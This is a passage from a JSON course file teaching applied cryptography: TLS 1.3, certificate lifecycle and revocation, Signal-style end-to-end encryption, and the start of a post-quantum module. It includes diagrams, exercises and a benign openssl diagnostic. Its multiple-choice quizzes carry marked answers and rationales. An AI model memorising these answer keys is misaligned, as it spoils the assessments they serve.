          "explain": "<div class=\"explain\"><h4>What changed in TLS 1.3</h4><ul><li><strong>1-RTT handshake</strong>: the client sends its key share inside the very first <code>ClientHello</code>. The server replies with <code>ServerHello</code>, then immediately encrypts the rest of the handshake (including its certificate and <code>Finished</code> message).</li><li><strong>Mandatory Forward Secrecy</strong>: TLS 1.3 only allows ephemeral key exchange (<code>ECDHE</code> / <code>DHE</code>). Even if an attacker steals the server's private key next year, they cannot decrypt traffic recorded today.</li><li><strong>Modern ciphers only</strong>: only authenticated encryption (AEAD) ciphers like <code>AES-GCM</code> and <code>ChaCha20-Poly1305</code> are allowed. Legacy CBC, RC4, SHA-1, and RSA key transport are gone.</li></ul><h4>What stays visible on the wire</h4><p>Standard TLS 1.3 still sends the <strong>SNI</strong> (Server Name Indication, the domain name) in plaintext inside <code>ClientHello</code> unless Encrypted Client Hello (ECH) is enabled.</p></div>",
          "simple": {
            "title": "Cert rides encrypted",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ClientHello</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">key shares</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">cert encrypted</text></svg>"
          },
          "recall": "TLS 1.3 = 1-RTT, mandatory forward secrecy (ECDHE only), AEAD ciphers only, and encrypted server certificates. Recording traffic + stealing the server key later still cannot decrypt it.",
          "quiz": [
            {
              "q": "In the trace, which message actually proves the server owns the certificate's private key?",
              "o": [
                "ServerHello; it contains the server's ephemeral key share",
                "CertificateVerify; a signature over the handshake transcript made with the certificate key",
                "EncryptedExtensions; only the certificate holder can send them",
                "The NewSessionTicket issued after the handshake"
              ],
              "a": 1,
              "why": "The transcript signature is the proof of possession; the key share is ephemeral and unauthenticated until CertificateVerify binds it.",
              "d": {
                "0": "The ServerHello key share is ephemeral and unauthenticated at that point; anyone could have sent it; the proof arrives when the certificate's key signs the transcript, binding the share to the identity.",
                "2": "EncryptedExtensions prove nothing about the certificate; encryption under the shared key shows possession of the key-agreement result, which an active attacker running their own key agreement also holds; only the transcript signature binds the certificate.",
                "3": "The NewSessionTicket arrives after authentication completes; it is resumption material issued by the authenticated party; it proves nothing about possession during the original handshake."
              }
            },
            {
              "q": "A legacy client offers TLS_RSA_WITH_AES_128_CBC_SHA. Why does a TLS 1.3-only server reject it?",
              "o": [
                "CBC ciphers are always cryptographically broken",
                "TLS 1.3 removed RSA key transport entirely; key agreement must be (EC)DHE, so static-RSA suites cannot be negotiated",
                "The client would also need to support 0-RTT",
                "The suite's key length is below modern policy"
              ],
              "a": 1,
              "why": "TLS 1.3 defines an entirely new suite set with ephemeral DH mandatory; static RSA key transport violates forward secrecy by design and was dropped.",
              "d": {
                "0": "CBC's historical problems motivated the move to AEAD but were not the removal reason; TLS 1.3 dropped the entire static-RSA key-transport mechanism and defined a new suite set; the criterion is the key exchange, not the mode of operation.",
                "2": "0-RTT support is server-optional and orthogonal; a client offering no early data negotiates TLS 1.3 normally; the rejection is about the suite's key exchange, not early data.",
                "3": "TLS 1.3's suites include 128-bit AES; key length was never the criterion; the criterion is static RSA versus ephemeral DH."
              }
            },
            {
              "q": "Why does 0-RTT resumption data risk replay attacks?",
              "o": [
                "Pre-shared keys are too short to be unique",
                "Early data is sent before the server contributes randomness and without full handshake state, so a captured 0-RTT record can be replayed within its validity window; APIs must treat it as non-idempotent",
                "0-RTT disables certificate verification entirely",
                "Replay only affects UDP-based QUIC transports"
              ],
              "a": 1,
              "why": "No server-side freshness input exists for early data, so the same recorded bytes can be accepted twice; that is why 0-RTT is restricted to safe requests.",
              "d": {
                "0": "PSK entropy is not the mechanism; resumption keys are high-entropy; the replay window exists because early data is sent before any server-side freshness contribution, whatever the key's quality.",
                "2": "Certificate verification still runs in 0-RTT handshakes; the replay risk concerns the early application data, not identity being unchecked; the two concerns live in different messages.",
                "3": "Replay is a protocol property of early data, not a transport artifact; QUIC inherits the same 0-RTT semantics and the same caution; the risk follows the design, not the UDP."
              }
            },
            {
              "q": "A teammate asks why TLS 1.3 removed RSA key transport when RSA is still fine for signatures. Apply the l1 crypto distinction between encryption and signatures: what property does key transport lack that ephemeral (EC)DHE provides?",
              "o": [
                "RSA signatures are computationally cheaper, so the removal was a performance choice",
                "Key transport encrypts the session key to the server; whoever records that ciphertext can decrypt it once the server's private key leaks (no forward secrecy), while ephemeral DH derives keys from secrets both sides erase; signatures prove identity, transport moves secrets; two different asymmetric jobs from the l1 lesson",
                "RSA cannot encrypt session keys larger than 256 bits",
                "Key transport fails on IPv6 networks"
              ],
              "a": 1,
              "why": "Encryption and signature are different asymmetric jobs: transport ties session secrecy to the long-term key's lifetime; ephemeral agreement decouples them; forward secrecy in one sentence.",
              "d": {
                "0": "Performance was a bonus, not the reason; RSA key transport was removed because its security property is wrong for modern requirements; a slower-but-forward-secure protocol would still have been chosen.",
                "2": "RSA-OAEP encrypts practical session-key sizes fine; the limitation story misses the actual property difference: transport binds secrecy to one long-term key, agreement does not.",
                "3": "Key transport is address-family-agnostic; the handshake runs identically over IPv6; the property at stake is key lifetime binding, not addressing."
              }
            }
          ]
        },
        {
          "id": "pkiops",
          "title": "PKI operations: issuance, revocation, rotation",
          "mins": 13,
          "puzzle": {
            "q": "Monitoring alerts: api.corp.example certificate expires in 72 hours. The on-call engineer renews it; new certificate installed, service restarted. Two weeks later a client reports a trust error. openssl against the live endpoint shows the NEW certificate, valid dates correct, chain present... and verify return code 21 (unable to verify the first certificate). The renewal worked. What did the renewal forget?",
            "hint": "A certificate is one link. What does the client actually receive from the server, and who assembles the rest?",
            "answer": "The new leaf was installed without updating the intermediate chain in the serving configuration; clients must receive the full chain (leaf plus intermediates) from the server, and a renewed certificate issued under a different intermediate breaks a chain file that was never touched. Return code 21 is precisely 'I have a leaf I cannot build a path from'. Renewal automation must treat chain, key and leaf as one atomic unit; the operational lesson of the whole module."
          },
          "analogy": {
            "model": "A certificate chain is a signed introduction chain: your aunt (root, in everyone's address book) vouches for your cousin (intermediate), who vouches for you (leaf). Clients trust the aunt blindly; but they must physically receive the cousin's letter to connect you to her.",
            "breaks": "Families are stable; certificate hierarchies rotate; intermediates get reissued, cross-signed and retired, so the introduction packet must be rebuilt at every renewal, not inherited. And the single-chain metaphor hides cross-signing: one intermediate can carry multiple valid paths, which is why chain-building tools disagree and why 'it works in my browser' is not a server-configuration test."
          },
          "practice": {
            "worked": "Reading the artifact's contradiction, narrating: verify code 10; the client evaluated validity dates and failed. OCSP good; the responder answered revocation, and the certificate is genuinely unrevoked. Two independent systems, two different questions, both correctly answered: the certificate is expired AND not revoked. The operational conclusion: expiry and revocation need separate monitors, and the artifact's real finding is that the expiry monitor either does not exist or fires into a void; because this state persisted past the expiry date.",
            "step2": "Nearly finished: you add expiry monitoring at 30, 14 and 7 days. One judgment remains: state the failure mode that monitoring still cannot prevent, and the automation property that does.",
            "step2sol": "Monitoring depends on humans acting on alerts; vacations, paging fatigue and unclear ownership let a 7-day warning die in an inbox. The property that actually prevents expiry outages is automated renewal (ACME or equivalent) with deployment verification, reducing human action to exception handling. Monitor to detect automation failure; automate to prevent the failure.",
            "step3": "Half done: the organization standardizes on ACME with DNS-01 challenge for wildcards. Finish the runbook: the four checks that must follow every automated renewal, and the one credential whose compromise changes the entire PKI story.",
            "step3sol": "Post-renewal checks: one; the live endpoint serves the full chain (verify return code 0 via a live handshake). Two; key matches certificate (public key comparison). Three; OCSP stapling refreshed. Four; the old certificate revoked where supported. The critical credential: the ACME account key or DNS API credential; whoever holds it can obtain trusted certificates for your domains, making it a root-equivalent secret needing the same protection and rotation story.",
            "blank": "Blank slate: your CA issues 90-day certificates and your fleet has 400 endpoints. Design the certificate lifecycle standard: issuance automation choice with rationale, renewal window, deployment verification, revocation path, and the inventory schema; the fields that let you answer 'which service uses which certificate with which key' in one query."
          },
          "critique": {
            "brief": "An operations engineer documents the key-compromise response. One step quietly leaves the compromise intact.",
            "code": "Suspected key compromise on api.corp.example.\nResponse:\n1. Generate new key pair on the host.\n2. Issue new certificate from same CA.\n3. Deploy, restart, verify chain.\n4. Keep old cert until expiry 'for smooth\n   transition'; clients may cache sessions.",
            "fix": "Skipping revocation leaves the compromised key trusted: the old certificate remains valid for anyone holding the stolen key; session caching is irrelevant, since a fresh TLS handshake with the old certificate succeeds until expiry. Correct: revoke via CRL/OCSP as part of the response, before or alongside reissue, and rely on stapled OCSP and short-lived certificates to make revocation checking real. The broken assumption: replacement supersedes; issuance adds trust, only revocation removes it."
          },
          "intro": "<p>Running <strong>PKI in production</strong> is mostly about lifecycle discipline: issuing short-lived certificates automatically (like <strong>ACME</strong>), rotating keys before expiry, and knowing how <strong>revocation</strong> (CRL, OCSP, OCSP stapling) works when a private key leaks.</p>",
          "artifact": {
            "caption": "openssl s_client -connect api.corp.example:443 -status",
            "type": "terminal",
            "body": "Certificate chain\n s:/CN=api.corp.example   i:/CN=Corp Issuing CA G2\n<span class=\"err\">Verify return code: 10 (certificate has expired)</span>\nOCSP response:\n  Cert Status: good\n  This Update: Dec 20 03:00:02 2026 GMT\n  Next Update: Dec 27 03:00:02 2026 GMT\n<span class=\"cm\"># cert expired Dec 18; OCSP says good because revocation != expiry</span>",
            "notes": "<p><span class=\"an\">Read</span>Two independent failures on one endpoint: validity failed client-side (expired Dec 18) while revocation is genuinely clean. Fix the class, not the instance; automate renewal via ACME or a cert manager so expiry stops being a human task.</p>"
          },
          "diagram": {
            "title": "CA chain of trust",
            "svg": "<svg viewBox=\"0 0 720 180\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"50\" width=\"160\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"120\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"12\">ROOT CA</text><text x=\"120\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">offline, HSM</text><rect x=\"280\" y=\"50\" width=\"160\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">INTERMEDIATE</text><text x=\"360\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">online, issuing</text><rect x=\"520\" y=\"50\" width=\"160\" height=\"50\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"600\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">LEAF CERT</text><text x=\"600\" y=\"90\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">short-lived</text><line x1=\"200\" y1=\"75\" x2=\"280\" y2=\"75\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,75 270,70 270,80\" fill=\"hsl(217 32% 30%)\"/><line x1=\"440\" y1=\"75\" x2=\"520\" y2=\"75\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"520,75 510,70 510,80\" fill=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"150\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">client walks leaf to root; a broken link fails validation</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>Issuance, rotation, and revocation</h4><ul><li><strong>Automated issuance (ACME)</strong>: tools like Certbot or cert-manager renew certificates automatically weeks before expiry so humans never cause outages at 2 AM.</li><li><strong>Short lifetimes</strong>: shorter-lived certificates shrink the damage window if a key leaks and force teams to automate renewal.</li><li><strong>Revocation checks</strong>: when a private key is compromised, the CA revokes the cert via a <strong>CRL</strong> (Certificate Revocation List) or <strong>OCSP</strong> (real-time status query). With <strong>OCSP stapling</strong>, the web server fetches a signed status receipt from the CA and attaches it during the TLS handshake for speed and privacy.</li></ul><h4>Common traps</h4><ul><li>Most browsers treat unreachable OCSP servers as 'soft-fail' (allowing the connection anyway), which is why short certificate lifetimes and CRLSets matter.</li><li>Renewing a certificate on disk does nothing until the web server or load balancer reloads it into memory.</li></ul></div>",
          "simple": {
            "title": "Leaf to root",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">leaf cert</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">issuing CA</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">offline root</text></svg>"
          },
          "recall": "Automate certificate renewal (ACME) and reload services cleanly. Use short lifetimes and OCSP stapling; revocation alone is often soft-fail in browsers.",
          "quiz": [
            {
              "q": "Why does OCSP report 'good' for a certificate that fails verification in the artifact?",
              "o": [
                "The OCSP responder is serving a stale cached answer",
                "OCSP answers revocation status only; expiry is checked by the client against the validity dates, a separate failure mode",
                "The connection did not negotiate TLS 1.3",
                "The certificate chain is incomplete"
              ],
              "a": 1,
              "why": "Revocation and validity are orthogonal: an unrevoked certificate can still be expired, and the responder truthfully reports only what it knows.",
              "d": {
                "0": "A stale cache would show a previous status, possibly revoked; the responder's answer is fully consistent with current state: unrevoked and expired; both systems agree once you separate their questions.",
                "2": "The negotiated version appears nowhere in the failure; verify code 10 is date arithmetic; invoking TLS 1.3 explains nothing about a validity window.",
                "3": "An incomplete chain yields verify codes 20 or 21 (unable to get local issuer, unable to verify the first certificate); the artifact's code 10 is specific: dates, not path building."
              }
            },
            {
              "q": "A private key for your public TLS certificate is suspected compromised. Correct response?",
              "o": [
                "Wait for the certificate to expire naturally",
                "Revoke via CRL/OCSP, issue a replacement on a newly generated key pair, and ensure relying parties actually check status",
                "Rename the certificate file on disk and restart",
                "Increase the key length and reissue on the same key"
              ],
              "a": 1,
              "why": "Revocation removes trust in the old pair; a fresh key pair removes the compromise. Reissuing on the same key fixes nothing.",
              "d": {
                "0": "Natural expiry leaves the compromised key trusted for the remaining validity; every day of waiting is a day of exposure; and waiting is not a response to an active incident.",
                "2": "Renaming a file changes nothing about trust; clients validate certificates from the wire, not from server filenames; the step is ritual, not remediation.",
                "3": "Key length does not repair a compromised key; the private key material itself leaked; a longer key generated through the same compromised process inherits the exposure."
              }
            },
            {
              "q": "Why do mature shops automate issuance with ACME rather than calendar reminders?",
              "o": [
                "ACME certificates are cryptographically stronger",
                "Manual renewal is the leading cause of TLS outages; ACME validates domain control and renews on schedule without human steps",
                "ACME removes the need for a certificate authority",
                "Browsers reject certificates older than 90 days"
              ],
              "a": 1,
              "why": "The failure mode ACME eliminates is the forgotten renewal; the exact artifact shown; not the cryptography itself.",
              "d": {
                "0": "ACME certificates use the same underlying cryptography; the improvement is operational (automation eliminates the missed-renewal failure), which is why the answer names the failure mode, not the math.",
                "2": "ACME still requires a certificate authority; it automates issuance and renewal from one; the claim removes the wrong entity.",
                "3": "Browser acceptance is driven by validity periods and CA policy, with 90-day lifetimes now common precisely because automation makes them cheap; the causal arrow runs the other way."
              }
            },
            {
              "q": "A developer asks why the CA's signature on a certificate matters at all when the browser could just check the domain. Ground the answer in the l1 crypto lesson on digital signatures and key distribution: what does the CA signature actually establish?",
              "o": [
                "It proves the certificate has not been modified in transit; integrity during download",
                "It binds a specific public key to a specific identity with an assertion from a party the relying party already trusts; the l1 lesson: signatures provide authenticity from a known signer, solving the key-distribution problem (how do I know this key is really api.corp.example's?) that raw TLS without PKI cannot answer",
                "It certifies the server's uptime and reliability",
                "It encrypts the traffic between client and server"
              ],
              "a": 1,
              "why": "The signature answers the bootstrapping question; why trust this key; by chaining to a pre-trusted root; it is the l1 key-distribution problem solved with a trust anchor, not a transport guarantee.",
              "d": {
                "0": "Transit integrity comes from the TLS channel itself; the signature's job is trust anchoring: binding key to identity under a pre-trusted root, which survives even a fully honest download.",
                "2": "Uptime and reliability are operations metrics no certificate asserts; a certificate speaks only to identity and key binding over a validity window.",
                "3": "The signature authenticates the certificate; traffic encryption comes from the negotiated session keys; confusing the two misses which artifact does which job."
              }
            }
          ]
        },
        {
          "id": "e2ee",
          "title": "E2EE & the Signal protocol",
          "mins": 12,
          "puzzle": {
            "q": "A secure messenger adds an optional feature: cloud backup of message history, encrypted with a key derived from the user's phone number. Marketing says: still end-to-end encrypted, now with backup! A security reviewer disagrees. Check the definition this module teaches: what single fact decides whether E2EE survives the backup, and does the phone-number key change it?",
            "hint": "E2EE is defined by who holds keys; who can derive a key from a phone number without asking the user?",
            "answer": "E2EE survives only if the endpoints exclusively hold the keys. A backup key derived from a phone number is derivable by the provider (and anyone who controls or guesses the number, via SMS) without the user generating or holding a secret; so the provider can read the backed-up history, and the claim fails. The reviewer is right: the backup ends E2EE for that history, exactly as the module's recall line states. The fix is a user-held recovery key, accepted with the honest trade-off that losing it loses the backup."
          },
          "analogy": {
            "model": "E2EE is a diary with a lock only you and your pen pal have keys for; the postal service (server) carries sealed envelopes it cannot open. A provider-held backup key is the postal service keeping a copy of your key 'in case you lose yours'; for the envelopes they have archived.",
            "breaks": "A postal service is legally barred from copying keys and has no interest; a messenger provider holds the backup infrastructure, the metadata and the derivation inputs; the incentive structure is different. And the metaphor's single key becomes many in the ratchet: per-message keys, prekeys, identity keys; a backup covers the archive, not the forward ratchet, which is why restored history and live sessions behave differently."
          },
          "practice": {
            "worked": "Tracing the artifact's ratchet, one property per line: X3DH setup mixes DH outputs (identity, signed prekey, one-time prekey) so the first message works while Bob is offline; asynchrony without server knowledge. Message one: Alice sends her ratchet public key plus ciphertext under a key derived from the shared secret. Message two: Bob advances the chain; KDF(chain key); a one-way step. Message three: each message uses a NEW key, deleted after use; per-message forward secrecy. The property chain: offline bootstrap, one-way ratchet, key erasure; each line exists to make one attack class fail.",
            "step2": "Nearly finished: the reviewer asks what an attacker who steals Bob's phone (with the current ratchet state) can read. One judgment remains: state precisely what is exposed and what is not, and which line of the artifact guarantees it.",
            "step2sol": "Exposed: messages decrypted from the current state FORWARD; the stolen ratchet derives future message keys until the ratchet is rotated by a new session. Not exposed: past messages; every used key was deleted, and each was derived one-way from a predecessor that no longer exists; the artifact's deletion line (keys erased after use) is the guarantee. Forward secrecy protects the past; the present state protects only until rotated.",
            "step3": "Half done: the product team must decide the backup design. Finish the decision memo: the three options (no backup, user-held recovery key, provider-held key), with the E2EE consequence and the honest UX cost of each.",
            "step3sol": "No backup: E2EE intact; cost; history dies with the device, support tickets rise. User-held recovery key: E2EE intact for backup; cost; users lose history irrecoverably when the key is lost, which must be stated plainly at setup. Provider-held key: backup convenient; cost; E2EE ends for the archived history, the provider is inside the trust boundary, and marketing must stop claiming otherwise. The memo's job is making the trade-off explicit rather than hiding it in a default.",
            "blank": "Blank slate: write the threat model one-pager for a new messenger: which assets the server can and cannot read under the Signal-style design, the three compromise scenarios (stolen phone, server compromise, provider subpoena) with what each exposes, and the one design choice that would end E2EE quietly."
          },
          "critique": {
            "brief": "A product manager's FAQ answer reassures users. One sentence quietly contradicts the protocol's own guarantee.",
            "code": "FAQ: Are my messages backed up securely?\nYes; backups are encrypted, and our servers\nuse the Signal protocol end-to-end.\nLost phone? Restore your full history from\nour cloud with just your phone number.",
            "fix": "Restoring full history from the provider's cloud with only a phone number means the provider (and anyone who can receive that number's SMS) can read the backup; the Signal protocol's per-message forward secrecy cannot cover an archive keyed by a guessable, provider-derivable input. Correct: restore from a backup encrypted under a user-held recovery key, and say plainly that a lost key means a lost archive. The broken assumption: encrypted equals end-to-end encrypted; the question is who holds the key, not whether one exists."
          },
          "intro": "<p><strong>End-to-End Encryption (E2EE)</strong> means only the sender and recipient hold the decryption keys; the messaging server only relays encrypted blobs it cannot read. The <strong>Signal Protocol</strong> sets the gold standard by combining offline key setup (<strong>X3DH</strong>) with the <strong>Double Ratchet</strong> so every single message gets a fresh key.</p>",
          "artifact": {
            "caption": "Signal-style session: key shares and ratchet step",
            "type": "log",
            "body": "[setup] Alice fetches Bob's prekey bundle (identity key, signed prekey, one-time prekey)\n[setup] shared secret = X3DH over DH(identity, signed prekey) + DH(ephemeral, prekey)\n[msg 1] Alice sends: header(ratchet_pub, n=0, pn=0) + AEAD(ciphertext)\n[msg 2] Bob derives new chain key: KDF(chain_key)  <span class=\"kw\">ratchet advances</span>\n<span class=\"err\">[msg 3] Each message uses a NEW message key; used keys are deleted</span>\n<span class=\"cm\"># compromise of today's key does not decrypt yesterday's or tomorrow's messages</span>",
            "notes": "<p><span class=\"an\">Read</span>Two properties in five lines: forward secrecy (keys ratchet forward, old ones deleted) and post-compromise security (future Diffie-Hellman ratchet steps heal a compromised session). The server never sees a private key.</p>"
          },
          "explain": "<div class=\"explain\"><h4>How the Signal Protocol protects chats</h4><ul><li><strong>X3DH (Extended Triple Diffie-Hellman)</strong>: recipients upload one-time 'prekeys' to the server so you can start an encrypted chat even while their phone is offline.</li><li><strong>Double Ratchet</strong>: continuously advances symmetric and Diffie-Hellman keys after every message. This gives you two huge wins:<ul><li><strong>Forward Secrecy</strong>: stealing today's key cannot decrypt yesterday's messages.</li><li><strong>Post-Compromise Security (Break-in Recovery)</strong>: even if an attacker steals a session key once, the ratchet heals after the next round-trip exchange.</li></ul></li></ul><h4>Common traps</h4><ul><li>Adding unencrypted (or provider-held-key) cloud backups completely undermines E2EE, because anyone who compromises the cloud account or subpoenas the provider can read the entire history.</li><li>E2EE protects message <em>content</em>, not <em>metadata</em> (who talked to whom, when, and from which IP).</li></ul></div>",
          "simple": {
            "title": "Server sees ciphertext",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"45\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"115\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">Alice keys</text><rect x=\"240\" y=\"45\" width=\"240\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">server: ciphertext</text><rect x=\"530\" y=\"45\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"605\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">Bob keys</text></svg>"
          },
          "recall": "E2EE keeps keys only on endpoints. Signal uses X3DH (offline setup) + Double Ratchet (forward secrecy + break-in recovery). Cloud backups with server-held keys break E2EE.",
          "quiz": [
            {
              "q": "In the artifact, what does deleting each message key after use provide?",
              "o": [
                "Smaller ciphertext on the wire",
                "Per-message forward secrecy; a leaked current key cannot decrypt previously sent messages",
                "Faster message delivery through the server",
                "Server-side search over message history"
              ],
              "a": 1,
              "why": "A key chain where each key is KDF-derived and erased means compromise reveals the future chain only after the next ratchet, never the past.",
              "d": {
                "0": "Ciphertext size is fixed by the AEAD and the message; key deletion changes nothing on the wire; the deletion is about state, not bytes.",
                "2": "Delivery speed is server infrastructure; the key lifecycle happens on the endpoints after receipt; the two are unrelated.",
                "3": "Server-side search requires the server to read content; deleted per-message keys are the exact opposite: they exist to keep the server (and everyone else) outside the content."
              }
            },
            {
              "q": "A secure messenger offers optional cloud backup of message history, encrypted with a key the provider holds. What does that change?",
              "o": [
                "Nothing; backups are always end-to-end encrypted",
                "It ends E2EE for the backed-up history: the provider now holds a key that can read those messages",
                "It only weakens group chats, not direct messages",
                "It strengthens forward secrecy for older messages"
              ],
              "a": 1,
              "why": "E2EE is defined by who holds keys; a provider-held backup key puts the provider inside the trust boundary for that history.",
              "d": {
                "0": "The claim is the exact inversion; provider-held backup keys put the provider inside the trust boundary for that history; encrypted is not the same as end-to-end encrypted.",
                "2": "The provider-held key reads everything it can decrypt; direct messages and group chats alike; scope depends on what was backed up, not on the chat type.",
                "3": "Forward secrecy protects the live ratchet's past; a backup archive held under a static provider key has no ratchet at all; the two mechanisms live on different artifacts."
              }
            },
            {
              "q": "Why does the protocol need prekeys at all?",
              "o": [
                "To store message history while offline",
                "So a recipient who is offline can still establish a session; the server serves pre-published key material without learning any private key",
                "To compress ciphertext before transmission",
                "To verify the server's TLS certificate"
              ],
              "a": 1,
              "why": "Asynchronous messaging requires the server to hand the sender usable key material before the recipient is awake; prekeys make that possible server-blind.",
              "d": {
                "0": "Offline history storage is what provider backups do; prekeys exist so a session can START while offline, which is a different problem on a different side of the exchange.",
                "2": "Prekeys are key material, not compression; ciphertext size is unchanged; the property they buy is asynchronous availability.",
                "3": "Server certificate verification is TLS's job on the transport hop; prekeys operate inside the messenger's own end-to-end layer, one level above TLS."
              }
            },
            {
              "q": "You join the office Wi-Fi (l2 wireless: WPA3-Enterprise, attacker-controlled AP not possible) and send Signal messages. Reusing the l2 wireless lesson, what does each layer actually protect, and what happens to a message captured between the phone and the AP?",
              "o": [
                "Nothing; the office Wi-Fi sees the plaintext message",
                "The WPA3 link layer encrypts the radio hop between device and AP; the Signal layer encrypts end-to-end regardless of the network. A capture at the AP sees the radio decryption but still holds only Signal ciphertext; two layers protecting different spans, and the E2EE span is the one that matters against the server",
                "WPA3 replaces the need for E2EE on trusted networks",
                "The message is safe only because port 443 is used"
              ],
              "a": 1,
              "why": "Link encryption (WPA3) protects the wireless hop; E2EE protects the full path including the server span; layered spans, and the lesson is knowing which threat each layer answers.",
              "d": {
                "0": "The radio hop is encrypted by WPA3, and the message body is Signal ciphertext regardless; 'plaintext on the Wi-Fi' contradicts both layers the question names.",
                "2": "WPA3 protects the link, not the path; the server span and the server operator remain outside its reach; trusted networks do not retire E2EE, they just make the link layer redundant with it.",
                "3": "Port choice is transport trivia; the protection comes from the encryption layers, which would behave identically on any port."
              }
            }
          ]
        },
        {
          "id": "quantum",
          "title": "Post-quantum & crypto-agility",
          "mins": 12,
          "puzzle": {
            "q": "Your CISO reads that a cryptographically relevant quantum computer is '10 years away' and asks why the team is spending money on migration now. You show them the harvest-now-decrypt-later pattern. They counter: our TLS sessions last minutes; nothing recorded today matters in 10 years. Find the flaw in that reasoning using this module's artifact: what, exactly, is being harvested?",
            "hint": "It is not the session that lives 10 years; it is the recorded bytes, and what they unlock.",
            "answer": "The harvest is the recorded ciphertext: today's RSA/ECDH-protected TLS sessions (and any public-key-protected data) captured now can be stored cheaply and decrypted once Shor-scale machines exist. The flaw in 'sessions last minutes' is that the confidentiality requirement outlives the session; medical records, strategy documents and credentials transmitted today must stay secret for years. The artifact's hybrid design (ML-KEM plus X25519) exists precisely so the recorded bytes of today are already protected against the adversary of 2036."
          },
          "analogy": {
            "model": "Harvest-now-decrypt-later is a thief photographing every locked safe in town today, knowing the lockpicks for those specific locks will be on sale next decade; the photographs cost pennies; the safes' contents wait patiently.",
            "breaks": "Safes hold their contents in one place; ciphertext travels and is copied at every hop; you cannot know which of your recorded sessions someone else archived. And locks are replaced in an afternoon, while cryptographic migration is a multi-year fleet operation; which is why the response starts now, long before the lockpicks ship."
          },
          "practice": {
            "worked": "Classifying the artifact's design, reasoning per element: the client share bundles a 32-byte X25519 ephemeral key and an 1184-byte ML-KEM-768 encapsulation key; two independent mechanisms in one ClientHello. The server replies with the ML-KEM ciphertext (1088 bytes); the encapsulation step only KEMs can do. The shared secret concatenates both legs' outputs. The design property: if ML-KEM's implementation has a flaw, the X25519 leg still protects the session, and vice versa. Hybrid is not redundancy theater; each leg covers the other's failure class.",
            "step2": "Nearly finished: your inventory lists RSA-2048 TLS termination, ECDSA code signing, AES-256-GCM data at rest. One judgment remains: for each item, state whether harvest-now-decrypt-later applies, and why the answer differs between the TLS item and the AES item.",
            "step2sol": "TLS termination: yes; recorded handshakes protected by RSA key agreement (or ECDH) are decryptable by a future quantum adversary. Code signing: a different exposure; future forgery of past-style signatures, not decryption of recorded data; the fix timeline differs accordingly. AES-256-GCM: essentially safe; Grover's algorithm only halves the effective key margin, which AES-256's headroom absorbs. The distinction: harvest targets public-key math, not symmetric primitives.",
            "step3": "Half done: the CISO approves a migration program. Finish the plan: the four workstreams crypto-agility requires, in dependency order, each with its concrete first deliverable.",
